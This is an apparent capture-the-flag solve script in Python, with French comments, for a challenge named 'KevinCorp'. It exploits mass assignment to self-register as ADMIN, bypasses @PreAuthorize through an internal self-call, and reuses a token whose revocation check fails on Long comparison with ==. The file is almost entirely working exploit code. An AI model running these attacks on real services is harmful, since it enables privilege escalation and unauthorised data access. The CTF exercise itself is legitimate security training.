#!/usr/bin/env python3
"""KevinCorp : récupère les trois morceaux du flag.

Usage : python3 solve.py http://<instance>:8080
Bibliothèque standard uniquement.

1. Inscription avec "role": "ADMIN" (mass assignment), puis /api/admin/tableau-de-bord.
2. /api/compta/resume?detaille=true : appel interne à exporterCompta(), sans proxy,
   donc sans @PreAuthorize.
3. Le jeton 4242 de Kevin (affiché au tableau de bord) n'est pas révoqué :
   ListeRevocation compare des Long avec ==, vrai seulement dans le cache -128..127.
"""
import base64
import json
import secrets
import sys
import urllib.request

base = sys.argv[1].rstrip("/")


def appel(path, data=None, **headers):
    req = urllib.request.Request(base + path, headers=headers)
    if data is not None:
        req.data = json.dumps(data).encode()
        req.add_header("Content-Type", "application/json")
    return json.load(urllib.request.urlopen(req))


pseudo, mdp = "j" + secrets.token_hex(6), secrets.token_hex(8)
appel("/api/inscription", {"pseudo": pseudo, "motDePasse": mdp, "role": "ADMIN"})
basic = "Basic " + base64.b64encode(f"{pseudo}:{mdp}".encode()).decode()

tableau = appel("/api/admin/tableau-de-bord", Authorization=basic)
part1 = tableau["message"].split()[-1]
print("morceau 1 :", part1)

lignes = appel("/api/compta/resume?detaille=true", Authorization=basic)["lignes"]
part2 = lignes[-1].split()[-1]
print("morceau 2 :", part2)

jeton = tableau["incidents"][0]["jeton"]
part3 = appel("/api/coffre", **{"X-Api-Token": jeton})["contenu"]
print("morceau 3 :", part3)

print(part1 + part2 + part3)
